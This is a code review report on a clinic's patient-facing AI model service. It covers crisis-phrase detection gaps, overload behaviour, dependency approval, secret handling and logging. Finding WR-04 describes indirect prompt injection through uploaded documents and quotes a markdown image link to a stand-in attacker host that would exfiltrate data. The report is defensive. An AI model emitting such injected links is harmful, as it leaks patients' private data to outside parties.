---
phase: 10-assistant-core-and-streaming
reviewed: 2026-12-15T00:00:00Z
depth: standard
files_reviewed: 49
files_reviewed_list:
  - .env.example
  - infra/docker-compose.yml
  - infra/prometheus.yml
  - libs/config.py
  - pyproject.toml
  - services/gateway/app.py
  - services/gateway/config.py
  - services/gateway/proxy.py
  - services/gateway/ratelimit.py
  - services/gateway/routing.py
  - services/knowledge/Dockerfile.assistant
  - services/knowledge/assistant/__init__.py
  - services/knowledge/assistant/answers.py
  - services/knowledge/assistant/app.py
  - services/knowledge/assistant/citations.py
  - services/knowledge/assistant/config.py
  - services/knowledge/assistant/graph.py
  - services/knowledge/assistant/guards.py
  - services/knowledge/assistant/prompt.py
  - services/knowledge/assistant/providers.py
  - services/knowledge/assistant/providers_anthropic.py
  - services/knowledge/assistant/resilience.py
  - services/knowledge/embedder_client.py
  - services/knowledge/search/service.py
  - tests/asgi_stream.py
  - tests/gateway/test_ratelimit.py
  - tests/gateway/test_routing.py
  - tests/gateway/test_streaming.py
  - tests/infra/test_prometheus_config.py
  - tests/knowledge/assistant/conftest.py
  - tests/knowledge/assistant/test_canary_scope.py
  - tests/knowledge/assistant/test_chat_api.py
  - tests/knowledge/assistant/test_citations.py
  - tests/knowledge/assistant/test_compose_assistant.py
  - tests/knowledge/assistant/test_graph_flows.py
  - tests/knowledge/assistant/test_guards.py
  - tests/knowledge/assistant/test_hygiene.py
  - tests/knowledge/assistant/test_prompt.py
  - tests/knowledge/assistant/test_provider_anthropic.py
  - tests/knowledge/assistant/test_provider_secrets.py
  - tests/knowledge/assistant/test_resilience.py
  - tests/knowledge/assistant/test_shutdown.py
  - tests/knowledge/assistant/test_through_gateway.py
  - tests/knowledge/assistant/test_tracer.py
  - tests/knowledge/search/test_retriever_adapter.py
  - tests/knowledge/test_compose_knowledge.py
  - tests/knowledge/test_metric_labels.py
  - tests/libs/test_dependency_extras.py
findings:
  critical: 1
  warning: 7
  info: 5
  total: 13
status: issues_found
---

# Phase 10: Code Review Report

**Reviewed:** 2026-12-15
**Depth:** standard
**Files Reviewed:** 49
**Status:** issues_found

## Summary

The 725 tests in the touched areas pass (`tests/knowledge/assistant`, `tests/gateway`, plus the infra, metric-label, dependency and retriever tests). The core design holds up. The retrieval scope comes only from the verified token. Question text stays out of logs, spans and the 422 body. The provider key is a `SecretStr` and is dropped from the dotenv source. Disconnect cleanup in the assistant is explicit. I fuzzed `CitationGate` against random delta splits and found no mismatch in 20,000 cases, so release does not depend on how the provider splits deltas.

The material problems are about patient safety and operational behaviour, not leakage:

- The emergency and self-harm detector misses ordinary phrasings. Those messages fall through to retrieval and get a "ask the front desk" answer.
- Admission control runs before the deterministic guard. Under load, an emergency message can receive a 503 instead of the fixed emergency text.
- A transitive dependency (`httpx2`) was installed without the recorded approval and is undeclared.

## Critical Issues

### CR-01: Emergency and self-harm detection misses common phrasings

**File:** `services/knowledge/assistant/guards.py:84-97`
**Issue:** `_EMERGENCY` is a short literal list. I ran `assess()` on realistic messages and all of these returned `proceed`:
- "i want to end it all"
- "thinking of taking my own life"
- "I took too many pills"
- "he collapsed and is not responding"
- "i cant catch my breath"
- "my chest hurts really bad"
- "im bleeding heavily"
- "k i l l myself"

They then go to retrieval. The likely outcome is abstain, which returns `REFUSAL_UNANSWERABLE` ("Please ask the front desk of your clinic"). That is the wrong response to suicidal ideation or an acute event in a patient-facing health product. The module docstring calls the list a best-effort backstop (T-10-21), but the gap is in the one route whose miss is harmful. Nothing downstream compensates. The system prompt only says to refuse medical advice, and the output filter does not look for crisis text.

**Fix:** Widen the emergency family and test the new phrases. The next step is to route on a safe default for crisis language rather than on retrieval abstention.
```python
re.compile(
    r"\b(?:end it all|end things|take my own life|taking my own life|dont want to live|no reason to live"
    r"|better off dead|kill myself|killing myself|end my life|want to die|suicide|suicidal|hurt myself|harm myself)\b"
),
re.compile(
    r"\b(?:cant (?:catch my )?breath(?:e)?|collapsed|not responding|took too many (?:pills|tablets)"
    r"|chest (?:hurts|pain|pains|tightness)|bleeding (?:heavily|badly)|passed out)\b"
),
```
Also collapse single-letter spacing ("k i l l") in `normalize_text` before matching. Treat any message that matches a crisis family as emergency regardless of retrieval.

## Warnings

### WR-01: Admission control runs before the guard, so emergency and refusal answers can return 503

**File:** `services/knowledge/assistant/app.py:318-320` (with `resilience.py:94-102`)
**Issue:** `bulkhead.admit(user.sub)` runs before the graph. Emergency, medical and clarify answers are fixed text and need no provider, yet they take an admission ticket. When the platform is at `concurrency + queue` (default 12), or the user is at the per-user cap, an emergency message gets `503 assistant busy` with `Retry-After: 5` instead of the emergency text. A slow provider is the most likely cause of saturation, and that is exactly when this path should still work.
**Fix:** Run `assess()` in the route before admission. For `emergency`, `medical` and `clarify` routes, stream the fixed text without a ticket. Admit only on the retrieve and generate path. Alternatively, return the fixed emergency body with 200 when admission fails and the guard says emergency.

### WR-02: The `do i have` pattern refuses ordinary booking questions as medical

**File:** `services/knowledge/assistant/guards.py:106-108`
**Issue:** The negative lookahead allows only a short word list. Confirmed `assess()` returns `medical` for:
- "do i have appointments tomorrow"
- "do i have the form"
- "do i have coverage for x ray"

The patient gets `REFUSAL_MEDICAL`. The comment on that pattern says the gap is accepted in one direction only. Here the false positive hits the assistant's main use. "explain my billing results" is also refused through the interpretation pattern.
**Fix:** Invert the logic. Match "do i have" only when followed by a symptom or condition vocabulary (for example `(?:a |an )?(?:cancer|diabetes|infection|flu|cold|covid|...)`), or drop the pattern. The prompt and output policy already cover diagnosis.

### WR-03: `httpx2` is an installed transitive dependency that was never recorded or approved

**File:** `pyproject.toml:88` (also `tests/knowledge/assistant/test_provider_anthropic.py:15`, `test_provider_secrets.py:15`)
**Issue:** The approval comment says "httpx2 was NOT in the resolved tree (nothing to approve)". The environment disagrees. `anthropic 1.17.0` lists `httpx2` in its requirements and `httpx2 2.18.1` is installed. The legitimacy gate (owner approval per package) therefore did not cover it. Two test files import `httpx2` directly even though it is not declared anywhere. `tests/libs/test_dependency_extras.py` pins the extras, but it cannot catch a transitive package.
**Fix:** Re-run the dry-run resolution, add `httpx2` and its own dependencies to the approval record, and correct the comment. Either pin `httpx2` in the `assistant` extra because the tests import it, or stop importing it in tests. Add a test that asserts the resolved tree equals the approved list.

### WR-04: Released text is not sanitised for links or markdown images

**File:** `services/knowledge/assistant/citations.py:269-321`, `services/knowledge/assistant/graph.py:215-216`
**Issue:** The citation gate guarantees only that a sentence carries a valid marker. Everything else the model writes is released verbatim, including `![x](https://attacker/?q=...)` and `[text](https://...)`. Retrieved chunks come from uploaded documents and are an indirect prompt-injection surface. The prompt escapes delimiters but cannot stop the model from repeating an injected markdown link. If any client renders markdown, that is a data-exfiltration and phishing path. Only `<`, `>`, `&` and `"` are escaped on the way in. Nothing is filtered on the way out.
**Fix:** Add a URL and markdown-link rule to `violates_output_policy`, or strip `http(s)://` and `](` from sentences in `_emit`. Document that clients must render `token` text as plain text.

### WR-05: Anthropic SDK debug logging can write full prompts, and nothing guards against it

**File:** `services/knowledge/assistant/providers_anthropic.py:103-107`
**Issue:** The retriever refuses to run when LangSmith tracing is on. The SDK client has no equivalent guard. With `ANTHROPIC_LOG=debug` (or a root logger at DEBUG), the SDK logs request options, which contain the system prompt plus the user message with the patient question and retrieved text. That bypasses the "never log the question" rule that the tests enforce only for the app's own logger.
**Fix:** In `AnthropicProvider._get_client`, refuse to build the client when `os.environ.get("ANTHROPIC_LOG", "").lower() == "debug"`. Set `logging.getLogger("anthropic").setLevel(logging.WARNING)` and do the same for `httpx2` and `httpcore`. Add a hygiene test that sets `ANTHROPIC_LOG=debug`.

### WR-06: The assistant API key is injected into every service that uses `env_file: .env`

**File:** `.env.example:61-65`, `infra/docker-compose.yml` (17 `env_file: .env` entries)
**Issue:** The comment says the key goes in `.env` and "Compose passes it to the assistant container alone". Compose's `env_file` copies every variable in `infra/.env` into each container that lists it, so any service with that block receives `ANTHROPIC_API_KEY` once the user fills it in. Only the assistant needs it. `AssistantSettings` drops the key from the dotenv source, but this does not stop the container environment from carrying it. The compose test does not check this.
**Fix:** Tell users to export the key in the host shell only, which is what the `${ANTHROPIC_API_KEY:-}` interpolation already supports. Or put the key in a separate `assistant.env` used only by the assistant service. Add a compose test asserting that no other service has the key in its environment.

### WR-07: The edge rate limiter fails open for the paid assistant group

**File:** `services/gateway/ratelimit.py:131-135`
**Issue:** On any Redis error the limiter allows the request. For `default` that is a reasoned choice. For `assistant` each request can cost a provider call, and the docstring says so. During a Redis outage the per-IP cost cap disappears and only the in-process bulkhead remains. Note that authentication also needs Redis (`get_current_user` fails closed on a denylist outage), so the two failure modes mostly coincide. If that is the reason, it should be written down.
**Fix:** Fail closed (429 or 503) for the `assistant` group, or keep an in-process fallback counter for that group. If the behaviour is intended, record the reasoning in the docstring.

## Info

### IN-01: A stream that never started loses its span and log event

**File:** `services/knowledge/assistant/app.py:224-270, 285-296`
**Issue:** `_event_stream` starts the span and records the outcome inside the generator. If the client disconnects before the first `__anext__`, `aclose()` on an unstarted generator runs no `finally`. The ticket is freed by `_ChatResponse`, which is correct, but the `assistant.chat` span is never ended and the log line is never written. `_record` also calls `span.end()` inside the `try`, so an exception from `set_attribute` skips the end.
**Fix:** Create the span in `chat()` and end it from `_ChatResponse.stream_response`'s `finally`. Move `span.end()` into its own `finally`.

### IN-02: Malformed JSON returns 422 before the 401

**File:** `services/knowledge/assistant/app.py:3-8`
**Issue:** The module docstring says authentication (401) comes before body validation (422). FastAPI parses the JSON body before it resolves dependencies, so an unauthenticated request with a body that is not valid JSON gets `422 json_invalid`. I confirmed this with the real app. Well-formed bodies do get 401 first. No data leaks, since the 422 body is sanitised.
**Fix:** Correct the docstring, or take the body as raw bytes and parse it after authentication.

### IN-03: The gateway relies on garbage collection to close the relay generator on disconnect

**File:** `services/gateway/proxy.py:315-330`
**Issue:** `StreamingResponse` is returned as-is. When the client goes away, the stream task is cancelled while `_relay` is suspended at `yield`, and the generator is closed only when it is finalised. The assistant side wraps its response in `_ChatResponse` to avoid this. The gateway test passes, but prompt closing of the upstream connection and of the assistant slot depends on the interpreter's collection timing.
**Fix:** Use the same explicit-close subclass pattern as `_ChatResponse`, or call `_close_shielded` from a response `finally`.

### IN-04: Gateway terminal detection fires on the event-name prefix

**File:** `services/gateway/proxy.py:239-242`
**Issue:** `terminal_seen` becomes true as soon as `\nevent: final` or `\nevent: error` appears. If the upstream dies partway through that frame, the gateway sees a terminal event and appends no fixed error frame. The client gets a truncated final frame. The gateway also buffers the whole request body (`await request.body()`, lines 153 and 278) with no cap. The assistant's 16 KB cap applies only after that.
**Fix:** Mark the terminal event seen only after the blank line that ends the frame. Add a body-size cap at the gateway for the streaming route.

### IN-05: Assorted unverified or loosely coupled settings

**File:** `services/knowledge/assistant/config.py:26`, `tests/gateway/test_streaming.py:526-533`
**Issue:**
- The default model id `claude-opus-5-5` is marked unverified (A-10-3). A wrong id only shows up at runtime as `provider_rejected`.
- The bounds test leaves out `queue_wait_seconds` (default 5 s) from the worst silent gap. The total is still under the 45 s idle limit, but there is no validator tying `first_token_timeout_seconds` (up to 60) to the gateway idle bound.

**Fix:** Verify the model id with a startup check or an integration smoke test. Include the queue wait in the bounds test, or validate the relationship in settings.

---

_Reviewed: 2026-12-15_
_Reviewer: Claude (gsd-code-reviewer)_
_Depth: standard_
